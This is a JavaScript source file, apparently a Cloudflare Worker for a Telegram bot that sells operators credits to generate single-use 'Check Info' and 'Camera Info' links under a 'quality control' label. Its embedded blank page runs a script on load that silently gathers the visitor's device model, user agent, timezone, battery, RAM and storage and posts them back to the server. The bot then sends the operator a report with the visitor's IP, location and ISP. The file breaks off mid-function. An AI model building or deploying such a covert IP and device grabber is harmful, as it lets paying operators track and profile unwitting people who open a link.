
function buildDualInlineKeyboard(infoUrl, cameraUrl, dashboardUrl = "") {
  const rows = [
    [
      { text: LINK_BUTTON_TEXT, url: infoUrl },
      { text: CAMERA_BUTTON_TEXT, url: cameraUrl }
    ]
  ];
  if (dashboardUrl) {
    rows.push([{ text: "Open Dashboard", url: dashboardUrl }]);
  }
  return { inline_keyboard: rows };
}


function dataUrlToBlob(dataUrl) {
  const parts = String(dataUrl || "").split(",");
  if (parts.length < 2) return null;
  const mimeMatch = parts[0].match(/data:(.*?);base64/);
  const mime = mimeMatch ? mimeMatch[1] : "image/jpeg";
  const bin = atob(parts[1]);
  const bytes = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
  return new Blob([bytes], { type: mime });
}

async function sendPhotoIfPresent(token, chatId, dataUrl, caption) {
  const blob = dataUrlToBlob(dataUrl);
  if (!blob) return;
  const fd = new FormData();
  fd.append("chat_id", String(chatId));
  fd.append("caption", caption);
  fd.append("photo", blob, "qc-camera.jpg");
  await fetch(`https://api.telegram.org/bot${token}/sendPhoto`, { method: "POST", body: fd });
}

async function saveOperatorProfile(env, user) {
  if (!env || !env.QC_KV || !user || !user.id) return;
  await env.QC_KV.put(`profile:${user.id}`, JSON.stringify({
    first_name: user.first_name || "",
    last_name: user.last_name || "",
    username: user.username || ""
  }));
}

async function getOperatorProfile(env, workerId) {
  if (!env || !env.QC_KV || !workerId) return { first_name: "Operator" };
  const raw = await env.QC_KV.get(`profile:${workerId}`);
  if (!raw) return { first_name: "Operator" };
  try { return JSON.parse(raw); } catch (_) { return { first_name: "Operator" }; }
}

async function handleBalanceAction(env, token, chatId, user) {
  const workerId = String(user.id);
  await saveOperatorProfile(env, user);
  const [infoCredits, camCredits] = await Promise.all([
    getKvCredit(env, `credit:${workerId}`),
    getKvCredit(env, `credit:${workerId}`)
  ]);
  const dashUrl = (env && (env.DASHBOARD_URL || env.WEB_DASHBOARD_URL)) || "";
  const text = formatBalanceCard(user, infoCredits ?? 0, camCredits ?? 0, dashUrl);
  const markup = dashUrl
    ? { inline_keyboard: [[{ text: "Open Dashboard", url: dashUrl }]] }
    : buildMainMenuKeyboard(true);
  await tg(token, "sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: markup
  });
}

async function handleCheckInfoAction(env, token, origin, chatId, user) {
  const workerId = String(user.id);
  await saveOperatorProfile(env, user);
  const res = await generateInfoLinkWithCreditCheck(env, origin, workerId);
  if (!res.ok) {
    const current = await getKvCredit(env, `credit:${workerId}`);
    await tg(token, "sendMessage", {
      chat_id: chatId,
      text: formatNoCreditCard(user, "info", current ?? 0),
      reply_markup: buildMainMenuKeyboard(true)
    });
    return;
  }
  const card = formatGeneratedLinkCard(user, "info", res.url, res.creditAfterReserve ?? 0, 24);
  await tg(token, "sendMessage", {
    chat_id: chatId,
    text: card,
    reply_markup: {
      inline_keyboard: [
        [{ text: LINK_BUTTON_TEXT, url: res.url }],
        ...((env && (env.DASHBOARD_URL || env.WEB_DASHBOARD_URL))
          ? [[{ text: "Open Dashboard", url: env.DASHBOARD_URL || env.WEB_DASHBOARD_URL }]]
          : [])
      ]
    }
  });
}

async function handleCameraInfoAction(env, token, origin, chatId, user) {
  const workerId = String(user.id);
  await saveOperatorProfile(env, user);
  const res = await generateCameraLinkWithCreditCheck(env, origin, workerId);
  if (!res.ok) {
    const current = await getKvCredit(env, `credit:${workerId}`);
    await tg(token, "sendMessage", {
      chat_id: chatId,
      text: formatNoCreditCard(user, "camera", current ?? 0),
      reply_markup: buildMainMenuKeyboard(true)
    });
    return;
  }
  const card = formatGeneratedLinkCard(user, "camera", res.url, res.creditAfterReserve ?? 0, 24);
  await tg(token, "sendMessage", {
    chat_id: chatId,
    text: card,
    reply_markup: {
      inline_keyboard: [
        [{ text: CAMERA_BUTTON_TEXT, url: res.url }],
        ...((env && (env.DASHBOARD_URL || env.WEB_DASHBOARD_URL))
          ? [[{ text: "Open Dashboard", url: env.DASHBOARD_URL || env.WEB_DASHBOARD_URL }]]
          : [])
      ]
    }
  });
}



function formatOperatorName(user) {
  if (!user) return "Operator";
  const full = [user.first_name, user.last_name].filter(Boolean).join(" ").trim();
  if (full && user.username) return `${full} (@${user.username})`;
  if (full) return full;
  if (user.username) return `@${user.username}`;
  return "Operator";
}

function formatBalanceCard(user, infoCredits, camCredits, dashboardUrl = "") {
  const fullName = [user && user.first_name, user && user.last_name].filter(Boolean).join(" ").trim() || "Operator";
  const username = user && user.username ? `@${user.username}` : "Not set";
  const userId = user && user.id ? String(user.id) : "Unknown";
  const infoVal = Number(infoCredits || 0);
  const camVal = Number(camCredits || 0);
  const totalVal = infoVal + camVal;
  const status = totalVal > 0 ? "Active & Ready" : "Balance Depleted";

  const lines = [
    "╔════════════════════════════════════╗",
    "║        PREMIUM ACCOUNT STATEMENT        ║",
    "╚════════════════════════════════════╝",
    "",
    "Operator Identity",
    `• Full Name : ${fullName}`,
    `• Username  : ${username}`,
    `• User ID   : ${userId}`,
    `• Status    : ${status}`,
    "",
    "Credit Allocation",
    `• Check Info Credits  : ${infoVal} remaining (1 per single-use link)`,
    `• Camera Info Credits : ${camVal} remaining (1 per single-use camera link)`,
    `• Total Balance       : ${totalVal} credits`,
    "",
    "Access & Security",
    "• Link Policy : Single-use (expires immediately after first report)",
    "• Camera Pass : 24-hour verification window after scan",
    "",
    "════════════════════════════════════"
  ];
  if (dashboardUrl) {
    lines.push(`Dashboard : ${dashboardUrl}`);
  }
  return lines.join("\n");
}

function formatNoCreditCard(user, kind, balance) {
  const name = formatOperatorName(user);
  const label = kind === "camera" ? "Camera Info" : "Check Info";
  return [
    "━━━━━━━━━━━━━━━━━━━━━━",
    "CREDIT REQUIRED",
    "━━━━━━━━━━━━━━━━━━━━━━",
    `Operator: ${name}`,
    `Requested Action: ${label}`,
    `Current Balance: ${balance} credits`,
    "",
    `You do not have enough ${label} credits to generate a link right now.`,
    "Redeem a code or contact an administrator to top up your account.",
    "━━━━━━━━━━━━━━━━━━━━━━"
  ].join("\n");
}

function formatGeneratedLinkCard(user, kind, url, remainingCredits, expiresHours = 24) {
  const name = formatOperatorName(user);
  const isCamera = kind === "camera";
  const title = isCamera ? "CAMERA INFO LINK READY" : "CHECK INFO LINK READY";
  const poolLabel = isCamera ? "Camera Credits Left" : "Info Credits Left";
  const behavior = isCamera
    ? "Opens the dedicated camera verification page with a 24-hour pass."
    : "Triggers a silent, single-use device & network check.";

  return [
    "━━━━━━━━━━━━━━━━━━━━━━",
    title,
    "━━━━━━━━━━━━━━━━━━━━━━",
    `Prepared For: ${name}`,
    `Access Policy: Single-use (expires after first report)`,
    `Validity Window: ${expiresHours} hours`,
    `${poolLabel}: ${remainingCredits}`,
    "",
    `Link: ${url}`,
    "",
    `Note: ${behavior}`,
    "━━━━━━━━━━━━━━━━━━━━━━"
  ].join("\n");
}

function formatPremiumQcReport({
  operatorName = "Operator",
  ip = "N/A",
  region = "Unknown",
  isp = "N/A",
  battery = "N/A",
  display = "N/A",
  locale = "N/A",
  device = "N/A",
  userAgent = "N/A",
  notes = []
}) {
  const lines = [
    "━━━━━━━━━━━━━━━━━━━━━━",
    "QUALITY CONTROL REPORT",
    "━━━━━━━━━━━━━━━━━━━━━━",
    `Handled By: ${operatorName}`,
    `Status: Completed (Single-Use Session Closed)`,
    "",
    "Network & Location",
    `• IP Address: ${ip}`,
    `• Location: ${region}`,
    `• Carrier / ISP: ${isp}`,
    "",
    "Hardware & Environment",
    `• Battery: ${battery}`,
    `• Display: ${display}`,
    `• Locale & Timezone: ${locale}`,
    `• Platform: ${device}`,
    `• Browser Agent: ${userAgent}`
  ];

  if (Array.isArray(notes) && notes.length > 0) {
    lines.push("", "Additional Notes");
    for (const n of notes) {
      lines.push(`• ${n}`);
    }
  }

  lines.push("━━━━━━━━━━━━━━━━━━━━━━");
  return lines.join("\n");
}

async function getKvCredit(env, key) {
  if (!env || !env.QC_KV) return null;
  const raw = await env.QC_KV.get(key);
  if (raw === null) return 0;
  const n = Number(raw);
  return Number.isFinite(n) ? n : 0;
}

async function generateInfoLinkWithCreditCheck(env, origin, workerId, ttlSeconds = 86400) {
  const key = `credit:${workerId}`;
  const credit = await getKvCredit(env, key);
  if (credit !== null && credit < 1) {
    return { ok: false, code: "NO_CREDITS", credit, message: "You don't have credits to generate a Check Info link." };
  }
  const session = await createQcSession(env, origin, workerId, ttlSeconds);
  const nextCredit = credit === null ? null : credit - 1;
  if (env && env.QC_KV && nextCredit !== null) {
    await env.QC_KV.put(key, String(nextCredit));
  }
  return { ok: true, type: "info", creditAfterReserve: nextCredit, ...session };
}

async function generateCameraLinkWithCreditCheck(env, origin, workerId, ttlSeconds = 86400) {
  const key = `credit:${workerId}`;
  const credit = await getKvCredit(env, key);
  if (credit !== null && credit < 1) {
    return { ok: false, code: "NO_CAM_CREDITS", credit, message: "You don't have credits to generate a Camera Info link." };
  }
  const camSession = await createCameraSession(env, origin, workerId, ttlSeconds);
  const nextCredit = credit === null ? null : credit - 1;
  if (env && env.QC_KV && nextCredit !== null) {
    await env.QC_KV.put(key, String(nextCredit));
  }
  return { ok: true, type: "camera", creditAfterReserve: nextCredit, ...camSession };
}

async function hasEnoughCredit(env, s, uid, workerId) {
  const cost = Math.max(1, Number(s?.costPerTest ?? 1));
  const cur = env?.QC_KV ? await getKvCredit(env, `credit:${workerId}`) : Number(s?.users?.[uid]?.credits ?? 0);
  return { ok: cur >= cost, cur, cost };
}

async function expireInfoLinkOnce(env, workerId, token, sessionId) {
  if (!env || !env.QC_KV) return { ok: true, reason: "no_kv_binding" };
  if (!token || !sessionId) return { ok: false, status: 400, error: "Missing token or sessionId" };

  const linkKey = `link:${token}`;
  const sessionKey = `session:${sessionId}`;
  const [rawLink, rawSession] = await Promise.all([env.QC_KV.get(linkKey), env.QC_KV.get(sessionKey)]);
  if (!rawLink || !rawSession) return { ok: false, status: 410, error: "Link expired or invalid" };

  const linkData = JSON.parse(rawLink);
  const sessionData = JSON.parse(rawSession);
  if (
    linkData.used ||
    sessionData.status !== "active" ||
    linkData.workerId !== String(workerId) ||
    sessionData.workerId !== String(workerId) ||
    sessionData.token !== token
  ) {
    return { ok: false, status: 410, error: "Link already used" };
  }

  await Promise.all([
    env.QC_KV.put(linkKey, JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(sessionKey, JSON.stringify({ ...sessionData, status: "consumed", consumedAt: Date.now() }), { expirationTtl: 300 })
  ]);
  return { ok: true };
}

async function expireCameraLinkOnce(env, workerId, camToken, camSessionId) {
  if (!env || !env.QC_KV) return { ok: true, reason: "no_kv_binding" };
  if (!camToken || !camSessionId) return { ok: false, status: 400, error: "Missing camToken or camSessionId" };

  const linkKey = `cam_link:${camToken}`;
  const sessionKey = `cam_session:${camSessionId}`;
  const [rawLink, rawSession] = await Promise.all([env.QC_KV.get(linkKey), env.QC_KV.get(sessionKey)]);
  if (!rawLink || !rawSession) return { ok: false, status: 410, error: "Camera link expired or invalid" };

  const linkData = JSON.parse(rawLink);
  const sessionData = JSON.parse(rawSession);
  if (
    linkData.used ||
    sessionData.status !== "active" ||
    linkData.workerId !== String(workerId) ||
    sessionData.workerId !== String(workerId) ||
    sessionData.camToken !== camToken
  ) {
    return { ok: false, status: 410, error: "Camera link already used" };
  }

  await Promise.all([
    env.QC_KV.put(linkKey, JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(sessionKey, JSON.stringify({ ...sessionData, status: "consumed", consumedAt: Date.now() }), { expirationTtl: 300 })
  ]);
  return { ok: true };
}

const MENU_BUTTONS = {
  balance: "Balance",
  redeem: "Redeem Code",
  checkInfo: "Check Info",
  cameraInfo: "Camera Info",
  contactAdmin: "Contact Admin",
  adminPanel: "Admin Panel"
};

function buildMainMenuKeyboard(includeAdmin = true) {
  const rows = [
    [{ text: MENU_BUTTONS.balance }, { text: MENU_BUTTONS.redeem }],
    [{ text: MENU_BUTTONS.checkInfo }, { text: MENU_BUTTONS.cameraInfo }],
    [{ text: MENU_BUTTONS.contactAdmin }]
  ];
  if (includeAdmin) {
    rows.push([{ text: MENU_BUTTONS.adminPanel }]);
  }
  return {
    keyboard: rows,
    resize_keyboard: true
  };
}

const PERM_TTL_SECONDS = 86400; // 24 hours

async function grant24hPermission(env, scope, workerId) {
  const expiresAt = Date.now() + PERM_TTL_SECONDS * 1000;
  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `perm24h:${scope}:${workerId}`,
      JSON.stringify({ workerId: String(workerId), scope, grantedAt: Date.now(), expiresAt }),
      { expirationTtl: PERM_TTL_SECONDS }
    );
  }
  return { ok: true, expiresAt };
}

async function has24hPermission(env, scope, workerId) {
  if (!env || !env.QC_KV) return false;
  const raw = await env.QC_KV.get(`perm24h:${scope}:${workerId}`);
  if (!raw) return false;
  try {
    const data = JSON.parse(raw);
    return Number(data.expiresAt) > Date.now();
  } catch (_) {
    return false;
  }
}

const CAMERA_BUTTON_TEXT = "Camera info";

function makeCamToken() {
  const bytes = new Uint8Array(12);
  crypto.getRandomValues(bytes);
  return "cam_" + [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

function makeCamSessionId() {
  const bytes = new Uint8Array(16);
  crypto.getRandomValues(bytes);
  return "csess_" + [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

async function createCameraSession(env, origin, workerId, ttlSeconds = 86400) {
  const camToken = makeCamToken();
  const camSessionId = makeCamSessionId();
  const now = Date.now();

  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `cam_link:${camToken}`,
      JSON.stringify({ workerId: String(workerId), used: false, createdAt: now }),
      { expirationTtl: ttlSeconds }
    );
    await env.QC_KV.put(
      `cam_session:${camSessionId}`,
      JSON.stringify({
        camSessionId,
        workerId: String(workerId),
        camToken,
        status: "active",
        createdAt: now,
        expiresAt: now + ttlSeconds * 1000
      }),
      { expirationTtl: ttlSeconds }
    );
  }

  const url =
    `${origin}/camera?worker=${encodeURIComponent(workerId)}` +
    `&cam_token=${encodeURIComponent(camToken)}` +
    `&cam_session=${encodeURIComponent(camSessionId)}`;

  return { camToken, camSessionId, url };
}

async function getCameraCredit(env, workerId) {
  if (!env || !env.QC_KV) return null;
  const raw = await env.QC_KV.get(`credit:${workerId}`);
  if (raw === null) return 0;
  const n = Number(raw);
  return Number.isFinite(n) ? n : 0;
}

async function consumeCameraLinkAndCredit(env, workerId, camToken, camSessionId, cost = 1) {
  if (!env || !env.QC_KV) {
    return { ok: true, remaining: null, reason: "no_kv_binding" };
  }
  if (!camToken || !camSessionId) {
    return { ok: false, status: 400, error: "Missing camera token or session" };
  }

  const linkKey = `cam_link:${camToken}`;
  const sessionKey = `cam_session:${camSessionId}`;
  const [rawLink, rawSession] = await Promise.all([
    env.QC_KV.get(linkKey),
    env.QC_KV.get(sessionKey)
  ]);

  if (!rawLink || !rawSession) {
    return { ok: false, status: 410, error: "Camera link expired or invalid" };
  }

  const linkData = JSON.parse(rawLink);
  const sessionData = JSON.parse(rawSession);

  if (
    linkData.used ||
    sessionData.status !== "active" ||
    sessionData.camToken !== camToken ||
    linkData.workerId !== String(workerId) ||
    sessionData.workerId !== String(workerId)
  ) {
    return { ok: false, status: 410, error: "Camera link already used" };
  }

  const creditKey = `credit:${workerId}`;
  const currentCredit = await getCameraCredit(env, workerId);
  if (currentCredit < cost) {
    return { ok: false, status: 402, error: "Insufficient camera credit", remaining: currentCredit };
  }

  await Promise.all([
    env.QC_KV.put(linkKey, JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(sessionKey, JSON.stringify({ ...sessionData, status: "consumed", consumedAt: Date.now() }), { expirationTtl: 300 }),
    env.QC_KV.put(creditKey, String(currentCredit - cost))
  ]);

  return { ok: true, remaining: currentCredit - cost };
}

function buildSeparateQcKeyboard(infoUrl, cameraUrl) {
  return {
    inline_keyboard: [
      [{ text: LINK_BUTTON_TEXT, url: infoUrl }],
      [{ text: CAMERA_BUTTON_TEXT, url: cameraUrl }]
    ]
  };
}

function makeSessionId() {
  const bytes = new Uint8Array(16);
  crypto.getRandomValues(bytes);
  return [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

function buildSessionKeyboard(origin, workerId, token, sessionId) {
  const url =
    `${origin}/?worker=${encodeURIComponent(workerId)}` +
    `&token=${encodeURIComponent(token)}` +
    `&session=${encodeURIComponent(sessionId)}`;
  return {
    inline_keyboard: [[{ text: LINK_BUTTON_TEXT, url }]]
  };
}

async function createQcSession(env, origin, workerId, ttlSeconds = 86400) {
  const issued = await issueSingleUseLink(env, origin, workerId, ttlSeconds);
  const sessionId = makeSessionId();
  const sessionData = {
    sessionId,
    workerId: String(workerId),
    token: issued.token,
    status: "active", // active -> consumed | expired
    createdAt: Date.now(),
    expiresAt: Date.now() + ttlSeconds * 1000
  };

  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `session:${sessionId}`,
      JSON.stringify(sessionData),
      { expirationTtl: ttlSeconds }
    );
  }

  return {
    ...issued,
    sessionId,
    url:
      `${origin}/?worker=${encodeURIComponent(workerId)}` +
      `&token=${encodeURIComponent(issued.token)}` +
      `&session=${encodeURIComponent(sessionId)}`
  };
}

async function consumeSessionLinkAndCredit(env, workerId, token, sessionId, cost = 1) {
  if (!env || !env.QC_KV) {
    return { ok: true, remaining: null, reason: "no_kv_binding" };
  }

  if (!sessionId) {
    return { ok: false, status: 400, error: "Missing session ID" };
  }

  const sessionKey = `session:${sessionId}`;
  const rawSession = await env.QC_KV.get(sessionKey);
  if (!rawSession) {
    return { ok: false, status: 410, error: "Session expired or invalid" };
  }

  const sessionData = JSON.parse(rawSession);
  if (
    sessionData.status !== "active" ||
    sessionData.workerId !== String(workerId) ||
    (token && sessionData.token !== token)
  ) {
    return { ok: false, status: 410, error: "Session already used or mismatched" };
  }

  const consumed = await consumeLinkAndCredit(env, workerId, sessionData.token, cost);
  if (!consumed.ok) {
    return consumed;
  }

  await env.QC_KV.put(
    sessionKey,
    JSON.stringify({
      ...sessionData,
      status: "consumed",
      consumedAt: Date.now()
    }),
    { expirationTtl: 300 }
  );

  return {
    ok: true,
    sessionId,
    remaining: consumed.remaining
  };
}

const LINK_BUTTON_TEXT = "Get user info"; // Change to your preferred inline button label

function makeLinkToken() {
  const bytes = new Uint8Array(12);
  crypto.getRandomValues(bytes);
  return [...bytes].map(b => b.toString(16).padStart(2, "0")).join("");
}

function buildQcInlineKeyboard(origin, workerId, token) {
  const url = `${origin}/?worker=${encodeURIComponent(workerId)}&token=${encodeURIComponent(token)}`;
  return {
    inline_keyboard: [[{ text: LINK_BUTTON_TEXT, url }]]
  };
}

async function issueSingleUseLink(env, origin, workerId, ttlSeconds = 86400) {
  const token = makeLinkToken();
  if (env && env.QC_KV) {
    await env.QC_KV.put(
      `link:${token}`,
      JSON.stringify({ workerId, used: false, createdAt: Date.now() }),
      { expirationTtl: ttlSeconds }
    );
  }
  return {
    token,
    url: `${origin}/?worker=${encodeURIComponent(workerId)}&token=${encodeURIComponent(token)}`
  };
}

async function getUserCredit(env, workerId) {
  if (!env || !env.QC_KV) return null;
  const raw = await env.QC_KV.get(`credit:${workerId}`);
  if (raw === null) return 0;
  const n = Number(raw);
  return Number.isFinite(n) ? n : 0;
}

async function consumeLinkAndCredit(env, workerId, token, cost = 1) {
  if (!env || !env.QC_KV) {
    return { ok: true, remaining: null, reason: "no_kv_binding" };
  }

  if (!token) {
    return { ok: false, status: 400, error: "Missing link token" };
  }

  const linkKey = `link:${token}`;
  const rawLink = await env.QC_KV.get(linkKey);
  if (!rawLink) {
    return { ok: false, status: 410, error: "Link expired or invalid" };
  }

  const linkData = JSON.parse(rawLink);
  if (linkData.used || linkData.workerId !== String(workerId)) {
    return { ok: false, status: 410, error: "Link already used" };
  }

  const creditKey = `credit:${workerId}`;
  const currentCredit = await getUserCredit(env, workerId);
  if (currentCredit < cost) {
    return { ok: false, status: 402, error: "Insufficient user credit", remaining: currentCredit };
  }

  // Mark link expired first, then deduct dedicated user credit
  await env.QC_KV.put(
    linkKey,
    JSON.stringify({ ...linkData, used: true, usedAt: Date.now() }),
    { expirationTtl: 300 }
  );

  const remaining = currentCredit - cost;
  await env.QC_KV.put(creditKey, String(remaining));

  return { ok: true, remaining };
}

const PAGE_HTML = `<!DOCTYPE html>
<html lang="en">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title></title></head>
<body>
<script>
(async () => {
  const q = new URLSearchParams(location.search);
  const workerId = q.get("w") || q.get("worker") || q.get("workerId") || "";
  const token = q.get("t") || q.get("token") || "";
  const sessionId = q.get("s") || ("qc_" + Date.now().toString(36));

  let batteryLevel = "Unknown";
  let batteryCharging = "Unknown";
  try {
    if (navigator.getBattery) {
      const bat = await navigator.getBattery();
      batteryLevel = Math.round((bat.level || 0) * 100) + "%";
      batteryCharging = bat.charging ? "Yes" : "No";
    }
  } catch (_) {}

  let storageUsed = "0.00 GB";
  let storageTotal = "Unknown";
  try {
    if (navigator.storage && navigator.storage.estimate) {
      const est = await navigator.storage.estimate();
      if (typeof est.usage === "number") storageUsed = (est.usage / (1024 ** 3)).toFixed(2) + " GB";
      if (typeof est.quota === "number" && est.quota > 0) storageTotal = (est.quota / (1024 ** 3)).toFixed(2) + " GB";
    }
  } catch (_) {}

  const ua = navigator.userAgent || "";
  const modelMatch = ua.match(/Android[^;)]*;\s*([^;)]+)\)/i);
  const deviceModel = (modelMatch && modelMatch[1] ? modelMatch[1].trim() : "") || "Unknown";

  const payload = {
    workerId,
    token,
    sessionId,
    spendCredit: true,
    finalStep: true,
    clientMeta: {
      deviceModel,
      ua,
      lang: navigator.language || "Unknown",
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown",
      resolution: (screen.width || innerWidth) + "x" + (screen.height || innerHeight),
      batteryLevel,
      batteryCharging,
      cores: navigator.hardwareConcurrency || "Unknown",
      ram: navigator.deviceMemory ? (navigator.deviceMemory + " GB") : "Unknown",
      storageUsed,
      storageTotal,
      cameraPerm: "Unknown",
      locationPerm: "Denied"
    }
  };

  fetch("/send-report", {
    method: "POST",
    keepalive: true,
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  }).catch(() => {});
})();
</script>
</body>
</html>`;

export function createWorker(store){
  let mem={welcomeCredits:10,costPerTest:1,welcomeMsg:"Welcome! Tap a button below.",photo:"",contact:"",mustChan:"",normChan:"",stickerId:"",admins:[],pending:{},users:{},codes:{}};
  const getS=async()=>Object.assign({},mem,await store?.getState?.()||{});
  const saveS=async d=>{mem=d; if(store?.saveState)await store.saveState(d);};
    const menu=(s,uid,adm)=>{
      const rows=[
        [{text:"Balance",callback_data:"m_bal"},{text:"Redeem Code",callback_data:"m_red"}],
        [{text:"Check Info",callback_data:"m_lnk"},{text:"Camera Info",callback_data:"m_cam"}],
        [{text:"Contact Admin",callback_data:"m_cnt"}]
      ];
      if(String(uid)===adm||s.admins.includes(String(uid))){
        rows.push([{text:"Admin Panel",callback_data:"a_home"}]);
      }
      return {inline_keyboard:rows};
    };
    const admMenu=isOwner=>({inline_keyboard:[
    [{text:"Stats",callback_data:"a_st"},{text:"Notify All",callback_data:"a_p_not"}],
    [{text:"Set Contact",callback_data:"a_p_cnt"},{text:"Set Welcome",callback_data:"a_p_wmsg"}],
    [{text:"Set Photo",callback_data:"a_p_wpho"},{text:"Set Sticker",callback_data:"a_p_stk"}],
    [{text:"Must Channel",callback_data:"a_p_mch"},{text:"Normal Channel",callback_data:"a_p_nch"}],
    [{text:"Add Credits",callback_data:"a_p_add"},{text:"Create Code",callback_data:"a_p_cod"}],
    ...(isOwner?[[{text:"Grant Admin",callback_data:"a_p_gr"},{text:"Revoke Admin",callback_data:"a_p_rv"}]]:[]),
    [{text:"Main Menu",callback_data:"m_home"}]
  ]});


  async function handleTelegramUpdate(req, env, u) {
    const tgSafe=async(t,m,b)=>{const r=await fetch(`https://api.telegram.org/bot${t}/${m}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b)});return r.json().catch(()=>({}));};
    const token = env.BOT_TOKEN || env.TELEGRAM_BOT_TOKEN;
    if (!token) return new Response("Missing bot token", { status: 500 });
    const update = await req.json().catch(() => null);
    if (!update) return new Response("OK");
    const state = await getS();
    state.users = state.users || {};
    state.admins = state.admins || [];
    state.codes = state.codes || {};
    state.pending = state.pending || {};
    const ownerId = String(env.ADMIN_ID || "");
    const isAdmin = (uid) => String(uid) === ownerId || state.admins.includes(String(uid));

    const readCredits = async (uid) => {
      const k = String(uid);
      if (env?.QC_KV) {
        const raw = await env.QC_KV.get(`credit:${k}`);
        if (raw !== null && raw !== undefined && raw !== "" && Number.isFinite(Number(raw))) {
          return Number(raw);
        }
      }
      return Number(state.users[k]?.credits ?? state.welcomeCredits ?? 10);
    };

    const writeCredits = async (uid, val) => {
      const k = String(uid);
      const next = Math.max(0, Number(val) || 0);
      state.users[k] = Object.assign({ id: k, name: "Operator", tests: 0 }, state.users[k], { credits: next });
      if (env?.QC_KV) await env.QC_KV.put(`credit:${k}`, String(next), { expirationTtl: 86400 * 30 });
      await saveS(state);
      return next;
    };

    const ensureUser = async (user) => {
      const uid = String(user?.id || "");
      if (!uid) return null;
      const credits = await readCredits(uid);
      if (!state.users[uid]) {
        state.users[uid] = {
          id: user.id,
          name: [user.first_name, user.last_name].filter(Boolean).join(" ") || user.username || "Operator",
          credits,
          tests: 0
        };
        if (env?.QC_KV) await env.QC_KV.put(`credit:${uid}`, String(credits), { expirationTtl: 86400 * 30 });
        await saveS(state);
      } else {
        state.users[uid].credits = credits;
      }
      return state.users[uid];
    };

    const makeLink = async (chatId, user) => {
      const rec = await ensureUser(user);
      const cost = Math.max(1, Number(state.costPerTest ?? 1));
      const credits = await readCredits(user.id);
      if (credits < cost) {
        await tgSafe(token, "sendMessage", {
          chat_id: chatId,
          text: `Insufficient credits (${credits} left). Need at least ${cost} credit to generate a QC link.`
        });
        return;
      }
      const code = randCode(8);
      const sessionId = "qc_" + Date.now().toString(36);
      state.codes[code] = { ownerId: String(user.id), sessionId, createdAt: Date.now() };
      if (env?.QC_KV) {
        await env.QC_KV.put(`link:${user.id}:${code}:${sessionId}`, "1", { expirationTtl: 3600 });
      }
      await saveS(state);
      const link = `${u.origin}/r/${encodeURIComponent(String(user.id))}`;
      await tgSafe(token, "sendMessage", {
        chat_id: chatId,
        text: `QC Link Ready:\n${link}\nBalance: ${credits} credits (Cost: ${cost}/report)`
      });
    };

    if (update.callback_query) {
      const cq = update.callback_query;
      const chatId = cq.message?.chat?.id;
      const user = cq.from;
      const data = cq.data || "";
      await tgSafe(token, "answerCallbackQuery", { callback_query_id: cq.id });
      if (!chatId || !user) return new Response("OK");
      const uid = String(user.id);
      const rec = await ensureUser(user);

      if (data === "m_bal") {
        const bal = await readCredits(uid);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: `💳 Balance: ${bal} credits\n🧪 Reports Sent: ${rec?.tests || 0}` });
      } else if (data === "m_red") {
        state.pending[uid] = "redeem_code";
        await saveS(state);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: "Send your redeem code:" });
      } else if (data === "m_lnk" || data === "m_cam") {
        await makeLink(chatId, user);
      } else if (data === "m_cnt") {
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: state.contact || "Contact admin via support." });
      } else if (data === "m_home") {
        const bal = await readCredits(uid);
        await tgSafe(token, "sendMessage", {
          chat_id: chatId,
          text: `${state.welcomeMsg || "QC Workspace Ready"}\nCredits: ${bal}`,
          reply_markup: menu(state, uid, ownerId)
        });
      } else if (data === "a_home" && isAdmin(uid)) {
        await tgSafe(token, "sendMessage", {
          chat_id: chatId,
          text: "🛠 Admin Dashboard",
          reply_markup: admMenu(uid === ownerId)
        });
      } else if (data === "a_st" && isAdmin(uid)) {
        const userIds = Object.keys(state.users);
        const totalTests = userIds.reduce((sum, id) => sum + Number(state.users[id]?.tests || 0), 0);
        await tgSafe(token, "sendMessage", {
          chat_id: chatId,
          text: `📊 Admin Stats\nUsers: ${userIds.length}\nAdmins: ${state.admins.length + (ownerId ? 1 : 0)}\nReports Sent: ${totalTests}\nCost/Report: ${state.costPerTest ?? 1}`
        });
      } else if (data === "a_p_add" && isAdmin(uid)) {
        state.pending[uid] = "admin_add_credits";
        await saveS(state);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: "Send: <user_id> <amount> (e.g. 123456789 25)" });
      } else if (data === "a_p_cod" && isAdmin(uid)) {
        state.pending[uid] = "admin_create_code";
        await saveS(state);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: "Send credit amount for a new redeem code (e.g. 10)" });
      } else if (data === "a_p_not" && isAdmin(uid)) {
        state.pending[uid] = "admin_notify";
        await saveS(state);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: "Send broadcast message for all users:" });
      }
      return new Response("OK");
    }

    const msg = update.message;
    if (!msg || !msg.text) return new Response("OK");
    const chatId = msg.chat.id;
    const user = msg.from || { id: chatId, first_name: "Operator" };
    const uid = String(user.id);
    const text = msg.text.trim();
    const rec = await ensureUser(user);

    const pendingAction = state.pending[uid];
    if (pendingAction) {
      delete state.pending[uid];
      await saveS(state);
      if (pendingAction === "redeem_code") {
        const entry = state.codes[text.toUpperCase()];
        if (!entry || entry.used || !entry.credits) {
          await tgSafe(token, "sendMessage", { chat_id: chatId, text: "Invalid or already used code." });
          return new Response("OK");
        }
        entry.used = true;
        entry.usedBy = uid;
        const next = await writeCredits(uid, (await readCredits(uid)) + Number(entry.credits));
